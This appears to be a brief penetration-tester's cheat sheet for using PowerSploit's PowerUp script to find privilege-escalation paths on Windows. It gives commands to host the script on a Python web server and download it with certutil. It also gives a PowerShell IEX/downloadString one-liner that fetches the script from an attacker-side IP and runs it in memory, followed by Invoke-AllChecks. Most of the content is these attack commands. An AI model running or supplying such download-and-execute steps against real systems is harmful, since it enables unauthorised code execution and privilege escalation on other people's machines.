## Goals
* PowerSploit is a collection of Microsoft PowerShell modules that can be used to aid penetration testers during all phases of an assessment. 
* To check and PoE!!!
* If PowerShell is unrestricted!

## Ref
* https://github.com/PowerShellMafia/PowerSploit

## Sample usage
* https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1
* `git clone https://github.com/PowerShellMafia/PowerSploit`
* `cd ~/PowerSploit/Privesc`
* `python -m SimpleHTTPServer 80`

Download and run
* Can download but not able to run: `certutil.exe -urlcache -split -f http://192.168.136.133/PowerUp.ps1 PowerUp.ps1`
* **`PS > IEX(New-Object Net.WebClient).downloadString('http://10.10.14.14/PowerUp.ps1')`**
* **`Invoke-AllChecks` <=================== Check for PoE!!!!**
